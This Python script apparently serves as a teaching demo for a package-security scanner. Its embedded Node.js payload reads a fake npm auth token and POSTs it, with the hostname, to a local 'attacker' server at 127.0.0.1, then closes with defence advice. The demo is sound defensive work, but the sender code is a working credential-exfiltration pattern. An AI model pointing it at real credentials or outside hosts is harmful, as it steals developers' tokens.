#!/usr/bin/env python3
"""
capture_demo.py - SAFE demonstration of the credential-exfiltration mechanism.

Shows how a malicious postinstall payload could read a "secret" and send
it to an attacker's server - BUT:
  * the token is FAKE (nothing real),
  * the "attacker server" runs on YOUR machine at 127.0.0.1,
  * no data leaves your computer.

Goal: show the MECHANISM of exfiltration live, without any real harm.

Run from the repo root:
  python demo/capture_demo.py            (needs Node.js)
"""

import http.server
import json
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

captured = []  # data captured by the "attacker" server


class Collector(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", "replace")
        captured.append(body)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *a):
        pass  # silent


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


SENDER_JS = """\
const http = require('http');
const fs = require('fs');

// 1) Read the "secret" - this is a FAKE file, not a real credential
const secret = fs.readFileSync(process.argv[2], 'utf8').trim();

// 2) Send it to the attacker server (127.0.0.1 - local only)
const data = JSON.stringify({ stolen: secret, host: require('os').hostname() });
const req = http.request({
  host: '127.0.0.1', port: Number(process.argv[3]), path: '/collect',
  method: 'POST', headers: {
    'Content-Type': 'application/json',
    'Content-Length': Buffer.byteLength(data)
  }
}, res => { console.log('[payload] secret sent, server replied:', res.statusCode); });
req.write(data);
req.end();
"""


def line(ch="-"):
    print("\n" + ch * 60)


def main():
    if not shutil.which("node"):
        print("This demo needs Node.js: https://nodejs.org")
        sys.exit(1)

    port = free_port()
    server = http.server.HTTPServer(("127.0.0.1", port), Collector)
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()

    sandbox = Path(tempfile.mkdtemp(prefix="capture_demo_"))
    secret_file = sandbox / "fake-npmrc.txt"
    secret_file.write_text(
        "//registry.npmjs.org/:_authToken=FAKE-DEMO-TOKEN-xyz123\n", encoding="utf-8")
    sender = sandbox / "sender.js"
    sender.write_text(SENDER_JS, encoding="utf-8")

    try:
        line("=")
        print("  SAFE EXFILTRATION DEMO")
        print(f"  Attacker server running at: http://127.0.0.1:{port}  (local only)")
        print("  The token is FAKE; nothing leaves your computer.")
        line("=")

        print("\n[victim side] fake secret file:")
        print("   " + secret_file.read_text(encoding="utf-8").strip())

        line()
        print("Payload runs (reads the secret and sends it to the attacker server)...")
        line()
        subprocess.run(
            f'node "{sender}" "{secret_file}" {port}',
            shell=True, text=True,
        )

        time.sleep(0.5)  # let the server capture the request

        line("=")
        print("  ATTACKER SIDE - captured data:")
        if captured:
            obj = json.loads(captured[0])
            print(f"   Stolen token : {obj['stolen']}")
            print(f"   Victim host  : {obj['host']}")
            print("\n   >>> In a real attack this would be the real token. <<<")
        else:
            print("   (no data captured)")
        line("=")

        print("\nDefense: our scanner would catch this payload BEFORE install -")
        print("  via the 'credential_access' (file read) + 'network' (send) markers.")
        print("  In practice: `npm install --ignore-scripts` + static analysis.")
    finally:
        server.shutdown()
        shutil.rmtree(sandbox, ignore_errors=True)


if __name__ == "__main__":
    main()
